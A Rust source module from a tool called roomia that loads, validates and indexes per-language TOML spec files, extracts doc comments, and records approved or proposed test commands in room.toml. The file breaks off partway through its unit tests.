//! Language specs: one data-only TOML file per language (issue 112).
//!
//! A spec tells the inventory which extensions a language has, which folders to skip, where its
//! packages start, how to find imports, file docs and outline items with regexes, and how the
//! test gate finds a test command. Nothing in a spec runs code except `test_command`, and that one
//! is only used without asking when it comes from a built-in spec (see [`CommandTrust`]).
//!
//! Specs come from three places, later ones replacing earlier ones with the same id (the file
//! name without `.toml`):
//! - built in: `src/languages/builtin/*.toml`, embedded with `include_str!` in [`BUILT_IN`];
//! - the user: `<config>/roomia/languages/*.toml` (`$XDG_CONFIG_HOME/roomia` or
//!   `~/.config/roomia`);
//! - the room: `<room>/languages/*.toml` (`.roomia/languages/` in a project).
//!
//! A file that does not parse or check is skipped with a reason in [`LanguageSet::invalid`],
//! which `roomia languages` prints. Loading never fails.
//!
//! The writing guide is `docs/languages.md`.

use std::{
    collections::{BTreeMap, HashMap, HashSet},
    fs::{self, File},
    io,
    path::{Path, PathBuf},
};

use anyhow::{Context, Result};
use bstr::ByteSlice;
use gix_glob::{Pattern, wildmatch};
use regex::{Regex, RegexBuilder};
use serde::Deserialize;
use toml::Spanned;
use toml_edit::{DocumentMut, Item, Table, TableLike, value};

use crate::{quota::config_root, room::atomic_write};

/// Built-in specs as `(id, TOML text)`, in the order the test gate tries their markers.
/// Every file in `src/languages/builtin/` must be listed here (a test checks it).
pub const BUILT_IN: &[(&str, &str)] = &[
    ("rust", include_str!("languages/builtin/rust.toml")),
    (
        "typescript",
        include_str!("languages/builtin/typescript.toml"),
    ),
    ("c", include_str!("languages/builtin/c.toml")),
    ("clojure", include_str!("languages/builtin/clojure.toml")),
    ("cpp", include_str!("languages/builtin/cpp.toml")),
    ("csharp", include_str!("languages/builtin/csharp.toml")),
    ("dart", include_str!("languages/builtin/dart.toml")),
    ("elixir", include_str!("languages/builtin/elixir.toml")),
    ("erlang", include_str!("languages/builtin/erlang.toml")),
    ("go", include_str!("languages/builtin/go.toml")),
    ("groovy", include_str!("languages/builtin/groovy.toml")),
    ("haskell", include_str!("languages/builtin/haskell.toml")),
    ("java", include_str!("languages/builtin/java.toml")),
    (
        "javascript",
        include_str!("languages/builtin/javascript.toml"),
    ),
    ("julia", include_str!("languages/builtin/julia.toml")),
    ("kotlin", include_str!("languages/builtin/kotlin.toml")),
    ("lua", include_str!("languages/builtin/lua.toml")),
    (
        "objective-c",
        include_str!("languages/builtin/objective-c.toml"),
    ),
    ("ocaml", include_str!("languages/builtin/ocaml.toml")),
    ("perl", include_str!("languages/builtin/perl.toml")),
    ("php", include_str!("languages/builtin/php.toml")),
    ("python", include_str!("languages/builtin/python.toml")),
    ("r", include_str!("languages/builtin/r.toml")),
    ("ruby", include_str!("languages/builtin/ruby.toml")),
    ("scala", include_str!("languages/builtin/scala.toml")),
    ("shell", include_str!("languages/builtin/shell.toml")),
    ("swift", include_str!("languages/builtin/swift.toml")),
    ("zig", include_str!("languages/builtin/zig.toml")),
];

/// The folder name for user and room specs.
pub const DIR_NAME: &str = "languages";

/// Named captures an import pattern may use; `path` is required.
pub const IMPORT_CAPTURES: &[&str] = &["path"];
/// Named captures an outline pattern may use; `name` is required.
pub const OUTLINE_CAPTURES: &[&str] = &["name", "kind", "vis"];

/// A spec file larger than this is skipped.
const MAX_SPEC_BYTES: u64 = 256 * 1024;
/// At most this many entries in one list field.
const MAX_LIST: usize = 64;
/// Compiled size limit for one pattern. The `regex` crate runs in linear time, so this only
/// bounds memory.
const REGEX_SIZE_LIMIT: usize = 1 << 20;

/// Import patterns for files whose language has no spec (see `docs/languages.md`).
const GENERIC_IMPORTS: &[&str] = &[
    r#"^\s*#\s*include\s*["<](?<path>[^">]+)[">]"#,
    r#"^\s*(?:import|from|use|require_relative|require|include|source|load)\b\s*\(?\s*['"]?(?<path>[A-Za-z0-9_./@:-]+)"#,
];

/// Where a spec came from.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Origin {
    BuiltIn,
    /// `<config>/roomia/languages/ID.toml`.
    User(PathBuf),
    /// `<room>/languages/ID.toml`.
    Room(PathBuf),
}

impl Origin {
    /// Short description for listings: `built in`, `your config (PATH)`, `this room (PATH)`.
    pub fn describe(&self) -> String {
        match self {
            Self::BuiltIn => "built in".to_owned(),
            Self::User(path) => format!("your config ({})", path.display()),
            Self::Room(path) => format!("this room ({})", path.display()),
        }
    }

    fn short(&self) -> &'static str {
        match self {
            Self::BuiltIn => "built-in",
            Self::User(_) => "user",
            Self::Room(_) => "room",
        }
    }

    pub fn is_built_in(&self) -> bool {
        matches!(self, Self::BuiltIn)
    }
}

/// One `doc_comments` entry: a line prefix such as `//`, or a block such as `/** */`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum DocMarker {
    Line(String),
    Block { open: String, close: String },
}

impl DocMarker {
    fn opener(&self) -> &str {
        match self {
            Self::Line(prefix) => prefix,
            Self::Block { open, .. } => open,
        }
    }
}

/// A compiled outline pattern.
#[derive(Clone, Debug)]
pub struct OutlinePattern {
    pub regex: Regex,
    /// The pattern has a `vis` capture: only matches where it took part go to *Defines*.
    pub has_vis: bool,
}

/// One loaded language.
#[derive(Clone, Debug)]
pub struct LanguageSpec {
    /// The file name without `.toml`; also the `lang` of its files in the inventory.
    pub id: String,
    pub name: String,
    /// What a package root of this language is called (`crate`, `package`, `module`).
    pub module_label: String,
    /// Lowercase, without the dot.
    pub extensions: Vec<String>,
    pub ignore_dirs: Vec<String>,
    pub entry_points: Vec<String>,
    pub module_roots: Vec<String>,
    pub import_patterns: Vec<Regex>,
    pub doc_comments: Vec<DocMarker>,
    pub outline_patterns: Vec<OutlinePattern>,
    pub test_markers: Vec<String>,
    pub test_command: Option<String>,
    pub origin: Origin,
    /// The specs this one replaced, lowest first.
    pub replaces: Vec<Origin>,
}

/// A spec file that was skipped.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct InvalidFile {
    pub path: PathBuf,
    /// 1-based line of the problem, when it has one.
    pub line: Option<usize>,
    pub reason: String,
    /// What roomia did instead, in one sentence.
    pub action: String,
}

impl std::fmt::Display for InvalidFile {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self.line {
            Some(line) => write!(f, "{} line {}: ", self.path.display(), line)?,
            None => write!(f, "{}: ", self.path.display())?,
        }
        write!(f, "{} {}", self.reason, self.action)
    }
}

/// How the test gate may use a spec's `test_command`.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum CommandTrust {
    /// From a built-in spec, or the same text as the built-in spec of that id.
    Trusted,
    /// From a user or room spec, and the room approved this exact command.
    Approved,
    /// From a user or room spec and not approved: shown, never run.
    Proposed,
}

/// Every loaded spec plus the files that were skipped.
#[derive(Clone, Debug, Default)]
pub struct LanguageSet {
    specs: Vec<LanguageSpec>,
    by_extension: HashMap<String, usize>,
    invalid: Vec<InvalidFile>,
    notes: Vec<String>,
    built_in_commands: HashMap<String, String>,
    ignore_names: HashSet<String>,
    ignore_globs: Vec<Pattern>,
    generic_imports: Vec<Regex>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawSpec {
    name: Spanned<String>,
    #[serde(default)]
    module_label: Option<Spanned<String>>,
    extensions: Spanned<Vec<Spanned<String>>>,
    #[serde(default)]
    ignore_dirs: Vec<Spanned<String>>,
    #[serde(default)]
    entry_points: Vec<Spanned<String>>,
    #[serde(default)]
    module_roots: Vec<Spanned<String>>,
    #[serde(default)]
    import_patterns: Vec<Spanned<String>>,
    #[serde(default)]
    doc_comments: Vec<Spanned<String>>,
    #[serde(default)]
    outline_patterns: Vec<Spanned<String>>,
    #[serde(default)]
    test_markers: Vec<Spanned<String>>,
    #[serde(default)]
    test_command: Option<Spanned<String>>,
}

/// A problem in one spec file: the byte offset it points at and what is wrong.
struct Problem {
    at: Option<usize>,
    reason: String,
}

fn problem<T>(spanned: &Spanned<T>, reason: impl Into<String>) -> Problem {
    Problem {
        at: Some(spanned.span().start),
        reason: reason.into(),
    }
}

impl LanguageSet {
    /// Built-in specs only.
    pub fn built_in() -> Self {
        Self::from_dirs(None, None)
    }

    /// Built-in specs, then `<config>/roomia/languages`, then `<room>/languages` when `room` is
    /// given.
    pub fn load(room: Option<&Path>) -> Self {
        Self::from_dirs(config_root().as_deref(), room)
    }

    /// Built-in specs, then `user/languages`, then `room/languages`. `user` is the roomia config
    /// folder and `room` the room folder; missing folders are fine.
    pub fn from_dirs(user: Option<&Path>, room: Option<&Path>) -> Self {
        let mut set = Self::default();
        for pattern in GENERIC_IMPORTS {
            if let Ok(regex) = Regex::new(pattern) {
                set.generic_imports.push(regex);
            }
        }
        for (id, text) in BUILT_IN {
            let path = PathBuf::from(format!("built-in {id}.toml"));
            set.add(id, text, Origin::BuiltIn, &path);
        }
        set.built_in_commands = set
            .specs
            .iter()
            .filter_map(|spec| Some((spec.id.clone(), spec.test_command.clone()?)))
            .collect();
        if let Some(user) = user {
            set.add_dir(&user.join(DIR_NAME), Origin::User);
        }
        if let Some(room) = room {
            set.add_dir(&room.join(DIR_NAME), Origin::Room);
        }
        set.index();
        set
    }

    /// Specs in the order the test gate tries them: built-in order first, then other ids
    /// alphabetically.
    pub fn specs(&self) -> &[LanguageSpec] {
        &self.specs
    }

    pub fn get(&self, id: &str) -> Option<&LanguageSpec> {
        self.specs.iter().find(|spec| spec.id == id)
    }

    /// Files that were skipped, in load order.
    pub fn invalid(&self) -> &[InvalidFile] {
        &self.invalid
    }

    /// Remarks that are not errors, such as two languages claiming one extension.
    pub fn notes(&self) -> &[String] {
        &self.notes
    }

    /// The spec whose extension `rel` has, if any.
    pub fn for_path(&self, rel: &str) -> Option<&LanguageSpec> {
        let ext = Path::new(rel).extension()?.to_str()?.to_ascii_lowercase();
        self.by_extension.get(&ext).map(|&index| &self.specs[index])
    }

    /// Whether a folder named `name` is skipped by some spec's `ignore_dirs`.
    pub fn ignores_dir(&self, name: &str) -> bool {
        self.ignore_names.contains(name)
            || self.ignore_globs.iter().any(|glob| {
                glob.matches(
                    name.as_bytes().as_bstr(),
                    wildmatch::Mode::NO_MATCH_SLASH_LITERAL,
                )
            })
    }

    /// The import patterns used for files whose language has no spec.
    pub fn generic_imports(&self) -> &[Regex] {
        &self.generic_imports
    }

    /// How the gate may use `spec.test_command`; `None` when it has none. `approved` maps a
    /// language id to the exact command the room approved (see [`approved`]).
    pub fn command_trust(
        &self,
        spec: &LanguageSpec,
        approved: &BTreeMap<String, String>,
    ) -> Option<CommandTrust> {
        let command = spec.test_command.as_deref()?;
        if spec.origin.is_built_in()
            || self.built_in_commands.get(&spec.id).map(String::as_str) == Some(command)
        {
            Some(CommandTrust::Trusted)
        } else if approved.get(&spec.id).map(String::as_str) == Some(command) {
            Some(CommandTrust::Approved)
        } else {
            Some(CommandTrust::Proposed)
        }
    }

    fn add_dir(&mut self, dir: &Path, origin: fn(PathBuf) -> Origin) {
        let entries = match fs::read_dir(dir) {
            Ok(entries) => entries,
            Err(error) if error.kind() == io::ErrorKind::NotFound => return,
            Err(error) => {
                self.invalid.push(InvalidFile {
                    path: dir.to_owned(),
                    line: None,
                    reason: format!("could not read the folder: {error}."),
                    action: "Roomia loaded no language files from it.".to_owned(),
                });
                return;
            }
        };
        let mut paths: Vec<PathBuf> = entries
            .flatten()
            .map(|entry| entry.path())
            .filter(|path| path.extension().and_then(|e| e.to_str()) == Some("toml"))
            .collect();
        paths.sort();
        for path in paths {
            let id = path
                .file_stem()
                .and_then(|stem| stem.to_str())
                .unwrap_or_default()
                .to_owned();
            let text = match read_spec(&path) {
                Ok(text) => text,
                Err(reason) => {
                    self.skip(&path, &id, None, reason);
                    continue;
                }
            };
            self.add(&id, &text, origin(path.clone()), &path);
        }
    }

    fn add(&mut self, id: &str, text: &str, origin: Origin, path: &Path) {
        if !valid_id(id) {
            self.skip(
                path,
                id,
                None,
                "the file name must be the language id: lowercase letters, digits, - and _, \
                 starting with a letter or digit."
                    .to_owned(),
            );
            return;
        }
        match parse_spec(id, text, origin) {
            Ok(mut spec) => {
                if let Some(index) = self.specs.iter().position(|old| old.id == id) {
                    let old = &self.specs[index];
                    spec.replaces = old.replaces.clone();
                    spec.replaces.push(old.origin.clone());
                    self.specs[index] = spec;
                } else {
                    self.specs.push(spec);
                }
            }
            Err(problem) => {
                let line = problem.at.map(|at| line_of(text, at));
                self.skip(path, id, line, problem.reason);
            }
        }
    }

    fn skip(&mut self, path: &Path, id: &str, line: Option<usize>, reason: String) {
        let action = match self.get(id) {
            Some(kept) => format!(
                "Roomia skipped this file and kept the {} {id} spec.",
                kept.origin.short()
            ),
            None => format!("Roomia skipped this file; no {id} language is loaded."),
        };
        self.invalid.push(InvalidFile {
            path: path.to_owned(),
            line,
            reason,
            action,
        });
    }

    /// Orders the specs and builds the extension and ignore lookups.
    fn index(&mut self) {
        let built_in_order: HashMap<&str, usize> = BUILT_IN
            .iter()
            .enumerate()
            .map(|(index, (id, _))| (*id, index))
            .collect();
        self.specs.sort_by(|a, b| {
            let rank = |spec: &LanguageSpec| {
                built_in_order
                    .get(spec.id.as_str())
                    .copied()
                    .unwrap_or(usize::MAX)
            };
            rank(a).cmp(&rank(b)).then_with(|| a.id.cmp(&b.id))
        });

        // A room spec beats a user spec beats a built-in one; within a level the gate order wins.
        let level = |origin: &Origin| match origin {
            Origin::Room(_) => 0,
            Origin::User(_) => 1,
            Origin::BuiltIn => 2,
        };
        let mut order: Vec<usize> = (0..self.specs.len()).collect();
        order.sort_by_key(|&index| level(&self.specs[index].origin));
        self.by_extension.clear();
        for index in order {
            for ext in &self.specs[index].extensions {
                match self.by_extension.get(ext) {
                    Some(&winner) => self.notes.push(format!(
                        "Extension .{ext} is claimed by {} and {}; roomia uses {}.",
                        self.specs[winner].id, self.specs[index].id, self.specs[winner].id
                    )),
                    None => {
                        self.by_extension.insert(ext.clone(), index);
                    }
                }
            }
        }

        self.ignore_names.clear();
        self.ignore_globs.clear();
        for spec in &self.specs {
            for dir in &spec.ignore_dirs {
                if has_glob_meta(dir) {
                    if let Some(glob) = Pattern::from_bytes(dir.as_bytes()) {
                        self.ignore_globs.push(glob);
                    }
                } else {
                    self.ignore_names.insert(dir.clone());
                }
            }
        }
    }
}

fn read_spec(path: &Path) -> std::result::Result<String, String> {
    let meta = fs::metadata(path).map_err(|error| format!("could not read the file: {error}."))?;
    if meta.len() > MAX_SPEC_BYTES {
        return Err(format!(
            "the file is {} bytes; a language file may have at most {MAX_SPEC_BYTES}.",
            meta.len()
        ));
    }
    fs::read_to_string(path).map_err(|error| format!("could not read the file as UTF-8: {error}."))
}

fn valid_id(id: &str) -> bool {
    let mut chars = id.chars();
    chars
        .next()
        .is_some_and(|c| c.is_ascii_lowercase() || c.is_ascii_digit())
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_')
}

fn line_of(text: &str, at: usize) -> usize {
    text.as_bytes()[..at.min(text.len())]
        .iter()
        .filter(|b| **b == b'\n')
        .count()
        + 1
}

fn has_glob_meta(text: &str) -> bool {
    text.contains(['*', '?', '['])
}

fn parse_spec(id: &str, text: &str, origin: Origin) -> std::result::Result<LanguageSpec, Problem> {
    let raw: RawSpec = toml::from_str(text).map_err(|error| Problem {
        at: error.span().map(|span| span.start),
        reason: format!("{}.", error.message().trim().trim_end_matches('.')),
    })?;

    let name = raw.name.get_ref().trim().to_owned();
    if name.is_empty() {
        return Err(problem(&raw.name, "name must not be empty."));
    }
    let module_label = match &raw.module_label {
        Some(label) if label.get_ref().trim().is_empty() => {
            return Err(problem(label, "module_label must not be empty."));
        }
        Some(label) => label.get_ref().trim().to_owned(),
        None => "module".to_owned(),
    };

    if raw.extensions.get_ref().is_empty() {
        return Err(problem(
            &raw.extensions,
            "extensions must list at least one extension.",
        ));
    }
    let mut extensions = Vec::new();
    for ext in raw.extensions.get_ref() {
        let text = ext.get_ref();
        if text.starts_with('.') {
            return Err(problem(
                ext,
                format!(
                    "extension {text:?} must be written without the dot, as {:?}.",
                    text.trim_start_matches('.')
                ),
            ));
        }
        if text.is_empty()
            || !text.chars().all(|c| {
                c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '_' | '-' | '+')
            })
        {
            return Err(problem(
                ext,
                format!(
                    "extension {text:?} must be lowercase letters, digits, _, - or + (no dots; \
                     for x.d.ts write ts)."
                ),
            ));
        }
        extensions.push(text.clone());
    }

    let ignore_dirs = names(&raw.ignore_dirs, "ignore_dirs")?;
    let test_markers = names(&raw.test_markers, "test_markers")?;
    let entry_points = rel_paths(&raw.entry_points, "entry_points")?;
    let module_roots = rel_paths(&raw.module_roots, "module_roots")?;

    let mut import_patterns = Vec::new();
    for pattern in limited(&raw.import_patterns, "import_patterns")? {
        let regex = compile(pattern, IMPORT_CAPTURES, "path")?;
        import_patterns.push(regex);
    }
    let mut outline_patterns = Vec::new();
    for pattern in limited(&raw.outline_patterns, "outline_patterns")? {
        let regex = compile(pattern, OUTLINE_CAPTURES, "name")?;
        let has_vis = regex.capture_names().flatten().any(|name| name == "vis");
        outline_patterns.push(OutlinePattern { regex, has_vis });
    }

    let mut doc_comments = Vec::new();
    for marker in limited(&raw.doc_comments, "doc_comments")? {
        let parts: Vec<&str> = marker.get_ref().split_whitespace().collect();
        doc_comments.push(match parts.as_slice() {
            [prefix] => DocMarker::Line((*prefix).to_owned()),
            [open, close] => DocMarker::Block {
                open: (*open).to_owned(),
                close: (*close).to_owned(),
            },
            _ => {
                return Err(problem(
                    marker,
                    format!(
                        "doc comment {:?} must be a line prefix such as \"//\" or an opening \
                         and closing pair separated by one space such as \"/** */\".",
                        marker.get_ref()
                    ),
                ));
            }
        });
    }
    // Longest first, so `///` is tried before `//` and `/**` before `/*`.
    doc_comments.sort_by_key(|marker| std::cmp::Reverse(marker.opener().len()));

    let test_command = match &raw.test_command {
        Some(command) => {
            let text = command.get_ref().trim();
            if text.is_empty() {
                return Err(problem(
                    command,
                    "test_command must not be empty; leave it out instead.",
                ));
            }
            if text.contains(['\n', '\r']) {
                return Err(problem(command, "test_command must be one line."));
            }
            Some(text.to_owned())
        }
        None => None,
    };

    Ok(LanguageSpec {
        id: id.to_owned(),
        name,
        module_label,
        extensions,
        ignore_dirs,
        entry_points,
        module_roots,
        import_patterns,
        doc_comments,
        outline_patterns,
        test_markers,
        test_command,
        origin,
        replaces: Vec::new(),
    })
}

fn limited<'a>(
    list: &'a [Spanned<String>],
    field: &str,
) -> std::result::Result<&'a [Spanned<String>], Problem> {
    if list.len() > MAX_LIST {
        return Err(problem(
            &list[MAX_LIST],
            format!(
                "{field} has {} entries; at most {MAX_LIST} are allowed.",
                list.len()
            ),
        ));
    }
    Ok(list)
}

/// Folder or file names (globs allowed), never paths.
fn names(list: &[Spanned<String>], field: &str) -> std::result::Result<Vec<String>, Problem> {
    let mut out = Vec::new();
    for item in limited(list, field)? {
        let text = item.get_ref().trim();
        if text.is_empty() || text.contains(['/', '\\']) {
            return Err(problem(
                item,
                format!("{field} entry {text:?} must be a single file or folder name, not a path."),
            ));
        }
        if has_glob_meta(text) && Pattern::from_bytes(text.as_bytes()).is_none() {
            return Err(problem(
                item,
                format!("{field} entry {text:?} is not a valid glob."),
            ));
        }
        out.push(text.to_owned());
    }
    Ok(out)
}

/// Relative paths with `/`, no `..`.
fn rel_paths(list: &[Spanned<String>], field: &str) -> std::result::Result<Vec<String>, Problem> {
    let mut out = Vec::new();
    for item in limited(list, field)? {
        let text = item.get_ref().trim();
        let bad = text.is_empty()
            || text.starts_with('/')
            || text.contains('\\')
            || text.split('/').any(|part| part == "..");
        if bad {
            return Err(problem(
                item,
                format!(
                    "{field} entry {text:?} must be a relative path with / and no .. (use \".\" \
                     for the package folder itself)."
                ),
            ));
        }
        out.push(text.trim_end_matches('/').to_owned());
    }
    Ok(out)
}

fn compile(
    pattern: &Spanned<String>,
    allowed: &[&str],
    required: &str,
) -> std::result::Result<Regex, Problem> {
    let regex = RegexBuilder::new(pattern.get_ref())
        .size_limit(REGEX_SIZE_LIMIT)
        .build()
        .map_err(|error| {
            let detail = error.to_string();
            let last = detail.lines().last().unwrap_or_default().trim();
            let last = last.strip_prefix("error:").unwrap_or(last).trim();
            problem(
                pattern,
                format!(
                    "pattern {:?} is not a valid regex: {}.",
                    pattern.get_ref(),
                    last.trim_end_matches('.')
                ),
            )
        })?;
    let names: Vec<&str> = regex.capture_names().flatten().collect();
    if !names.contains(&required) {
        return Err(problem(
            pattern,
            format!(
                "pattern {:?} has no (?<{required}>...) capture.",
                pattern.get_ref()
            ),
        ));
    }
    if let Some(unknown) = names.iter().find(|name| !allowed.contains(name)) {
        return Err(problem(
            pattern,
            format!(
                "pattern {:?} uses the capture name {unknown:?}; allowed here: {}.",
                pattern.get_ref(),
                allowed.join(", ")
            ),
        ));
    }
    Ok(regex)
}

// ---------------------------------------------------------------------------
// Docs
// ---------------------------------------------------------------------------

/// The first paragraph of the comment block at the top of `source`, read with `markers`. A
/// shebang line is skipped; blank lines before the comment are skipped; the paragraph ends at a
/// blank comment line, the end of a block, or the first line that is not a doc comment.
pub fn leading_doc(source: &str, markers: &[DocMarker]) -> Option<String> {
    if markers.is_empty() {
        return None;
    }
    let source = source.strip_prefix('\u{feff}').unwrap_or(source);
    let mut lines = source.lines().peekable();
    if let Some(first) = lines.peek()
        && first.starts_with("#!")
        && !first.starts_with("#![")
    {
        lines.next();
    }

    let mut para: Vec<String> = Vec::new();
    let mut in_block: Option<&str> = None;
    for raw in lines {
        let trimmed = raw.trim();
        if let Some(close) = in_block {
            if let Some(before_end) = trimmed.strip_suffix(close) {
                let piece = before_end.trim_start_matches('*').trim();
                if !piece.is_empty() {
                    para.push(piece.to_owned());
                }
                break;
            }
            let piece = trimmed.trim_start_matches('*').trim();
            if piece.is_empty() {
                if !para.is_empty() {
                    break;
                }
            } else {
                para.push(piece.to_owned());
            }
            continue;
        }

        let found = markers.iter().find_map(|marker| {
            trimmed
                .strip_prefix(marker.opener())
                .map(|rest| (marker, rest))
        });
        match found {
            Some((DocMarker::Line(_), rest)) => {
                let text = rest.trim();
                if text.is_empty() {
                    if !para.is_empty() {
                        break;
                    }
                } else {
                    para.push(text.to_owned());
                }
            }
            Some((DocMarker::Block { close, .. }, rest)) => {
                if !para.is_empty() {
                    break;
                }
                if let Some(single) = rest.trim_end().strip_suffix(close.as_str()) {
                    let text = single.trim().trim_start_matches('*').trim();
                    if !text.is_empty() {
                        para.push(text.to_owned());
                    }
                    break;
                }
                let text = rest.trim();
                if !text.is_empty() {
                    para.push(text.to_owned());
                }
                in_block = Some(close);
            }
            None if trimmed.is_empty() && para.is_empty() => continue,
            None => break,
        }
    }
    (!para.is_empty()).then(|| para.join(" "))
}

/// The first line of the doc comment right above line `index` (0-based) of `lines`, skipping
/// decorator lines that start with `@`.
pub fn doc_above(lines: &[&str], index: usize, markers: &[DocMarker]) -> Option<String> {
    if markers.is_empty() {
        return None;
    }
    let mut block: Vec<&str> = Vec::new();
    let mut at = index;
    while at > 0 {
        at -= 1;
        let trimmed = lines[at].trim();
        if trimmed.starts_with('@') && block.is_empty() {
            continue;
        }
        let comment = markers.iter().any(|marker| match marker {
            DocMarker::Line(prefix) => trimmed.starts_with(prefix.as_str()),
            DocMarker::Block { open, close } => {
                trimmed.starts_with(open.as_str())
                    || trimmed.ends_with(close.as_str())
                    || (open.starts_with('/') && trimmed.starts_with('*'))
            }
        });
        if !comment || trimmed.is_empty() {
            break;
        }
        block.push(trimmed);
    }
    block.reverse();
    block.into_iter().find_map(|line| {
        let mut text = line;
        for marker in markers {
            match marker {
                DocMarker::Line(prefix) => {
                    if let Some(rest) = text.strip_prefix(prefix.as_str()) {
                        text = rest;
                        break;
                    }
                }
                DocMarker::Block { open, close } => {
                    if let Some(rest) = text.strip_prefix(open.as_str()) {
                        text = rest;
                    }
                    if let Some(rest) = text.strip_suffix(close.as_str()) {
                        text = rest;
                    }
                }
            }
        }
        let text = text.trim().trim_start_matches('*').trim();
        (!text.is_empty()).then(|| text.to_owned())
    })
}

// ---------------------------------------------------------------------------
// Test command approvals (room.toml `[languages]`)
// ---------------------------------------------------------------------------

/// The approved test commands in `<room>/room.toml`, `[languages.approved]`: language id to
/// the exact command. A missing file or table is empty.
pub fn approved(room: &Path) -> Result<BTreeMap<String, String>> {
    read_table(room, "approved")
}

/// The proposed test commands in `<room>/room.toml`, `[languages.proposed]`.
pub fn proposed(room: &Path) -> Result<BTreeMap<String, String>> {
    read_table(room, "proposed")
}

fn read_table(room: &Path, key: &str) -> Result<BTreeMap<String, String>> {
    let path = room.join("room.toml");
    let text = match fs::read_to_string(&path) {
        Ok(text) => text,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(BTreeMap::new()),
        Err(error) => return Err(error.into()),
    };
    let root: toml::Table =
        toml::from_str(&text).with_context(|| format!("reading {}", path.display()))?;
    let mut out = BTreeMap::new();
    if let Some(table) = root
        .get("languages")
        .and_then(|languages| languages.get(key))
        .and_then(toml::Value::as_table)
    {
        for (id, command) in table {
            if let Some(command) = command.as_str() {
                out.insert(id.clone(), command.to_owned());
            }
        }
    }
    Ok(out)
}

/// Records `command` as approved for language `id` in room.toml and drops its proposal.
pub fn approve(room: &Path, id: &str, command: &str) -> Result<()> {
    edit_room_toml(room, |doc| {
        let languages = table_mut(doc.as_table_mut(), "languages")?;
        table_mut(languages, "approved")?.insert(id, value(command));
        if let Some(proposed) = languages
            .get_mut("proposed")
            .and_then(Item::as_table_like_mut)
        {
            proposed.remove(id);
        }
        Ok(())
    })
}

/// Records `(id, command)` pairs under `[languages.proposed]` in room.toml.
pub fn propose(room: &Path, proposals: &BTreeMap<String, String>) -> Result<()> {
    if proposals.is_empty() {
        return Ok(());
    }
    edit_room_toml(room, |doc| {
        let languages = table_mut(doc.as_table_mut(), "languages")?;
        let table = table_mut(languages, "proposed")?;
        for (id, command) in proposals {
            table.insert(id, value(command));
        }
        Ok(())
    })
}

fn table_mut<'a>(parent: &'a mut dyn TableLike, key: &str) -> Result<&'a mut dyn TableLike> {
    parent
        .entry(key)
        .or_insert(Item::Table(Table::new()))
        .as_table_like_mut()
        .with_context(|| format!("{key} must be a table in room.toml"))
}

fn edit_room_toml(room: &Path, change: impl FnOnce(&mut DocumentMut) -> Result<()>) -> Result<()> {
    let lock = File::open(room)?;
    lock.lock()?;
    let path = room.join("room.toml");
    let original = match fs::read_to_string(&path) {
        Ok(text) => text,
        Err(error) if error.kind() == io::ErrorKind::NotFound => String::new(),
        Err(error) => return Err(error.into()),
    };
    let mut doc = original
        .parse::<DocumentMut>()
        .context("invalid room.toml")?;
    change(&mut doc)?;
    let updated = doc.to_string();
    if updated != original {
        atomic_write(&path, updated.as_bytes())?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fixtures() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src/languages/fixtures")
    }

    #[test]
    fn every_built_in_file_is_listed_and_valid() {
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src/languages/builtin");
        let mut on_disk: Vec<String> = fs::read_dir(&dir)
            .unwrap()
            .flatten()
            .filter_map(|entry| {
                let path = entry.path();
                (path.extension()? == "toml")
                    .then(|| path.file_stem()?.to_str().map(str::to_owned))?
            })
            .collect();
        on_disk.sort();
        let mut listed: Vec<String> = BUILT_IN.iter().map(|(id, _)| (*id).to_owned()).collect();
        listed.sort();
        assert_eq!(on_disk, listed, "list every builtin/*.toml in BUILT_IN");

        let set = LanguageSet::built_in();
        assert_eq!(set.invalid(), &[], "built-in specs must load");
        assert_eq!(set.notes(), &[] as &[String]);
        assert_eq!(
            set.specs()
                .iter()
                .map(|s| s.id.as_str())
                .collect::<Vec<_>>(),
            BUILT_IN.iter().map(|(id, _)| *id).collect::<Vec<_>>()
        );
        assert_eq!(set.for_path("a/b.rs").unwrap().id, "rust");
        assert_eq!(set.for_path("a/b.TSX").unwrap().id, "typescript");
        assert_eq!(set.for_path("a/b.js").unwrap().id, "javascript");
        assert!(set.ignores_dir("node_modules"));
        assert!(set.ignores_dir("target"));
        assert!(!set.ignores_dir("src"));
        assert_eq!(set.get("rust").unwrap().module_label, "crate");
    }

    #[test]
    fn javascript_extensions_resolve_to_javascript() {
        let set = LanguageSet::built_in();
        for path in ["a.js", "a.jsx", "a.mjs", "a.cjs"] {
            assert_eq!(set.for_path(path).unwrap().id, "javascript", "{path}");
        }
        for path in ["a.ts", "a.tsx"] {
            assert_eq!(set.for_path(path).unwrap().id, "typescript", "{path}");
        }
    }

    #[test]
    fn user_and_room_files_add_and_override_languages() {
        let root = fixtures().join("override");
        let set = LanguageSet::from_dirs(Some(&root.join("config")), Some(&root.join("room")));
        assert_eq!(set.invalid(), &[]);

        // The user replaces the built-in python; the room replaces the built-in typescript.
        let python = set.get("python").expect("user python");
        assert!(matches!(python.origin, Origin::User(_)));
        assert_eq!(python.replaces, vec![Origin::BuiltIn]);
        assert_eq!(set.for_path("x/y.py").unwrap().id, "python");

        let ts = set.get("typescript").expect("room typescript");
        assert!(matches!(ts.origin, Origin::Room(_)));
        assert_eq!(ts.replaces, vec![Origin::BuiltIn]);
        assert_eq!(ts.module_label, "workspace");
        // The room file claims .js too and wins it.
        assert_eq!(set.for_path("a.js").unwrap().id, "typescript");

        // Gate order: the built-in order, replaced ids keep their place.
        let ids: Vec<&str> = set.specs().iter().map(|s| s.id.as_str()).collect();
        let built_in: Vec<&str> = BUILT_IN.iter().map(|(id, _)| *id).collect();
        assert_eq!(ids, built_in);
    }

    #[test]
    fn a_bad_file_is_skipped_with_file_line_and_reason() {
        let root = fixtures().join("bad");
        let set = LanguageSet::from_dirs(None, Some(&root));
        let reasons: Vec<String> = set.invalid().iter().map(ToString::to_string).collect();
        let find = |name: &str| {
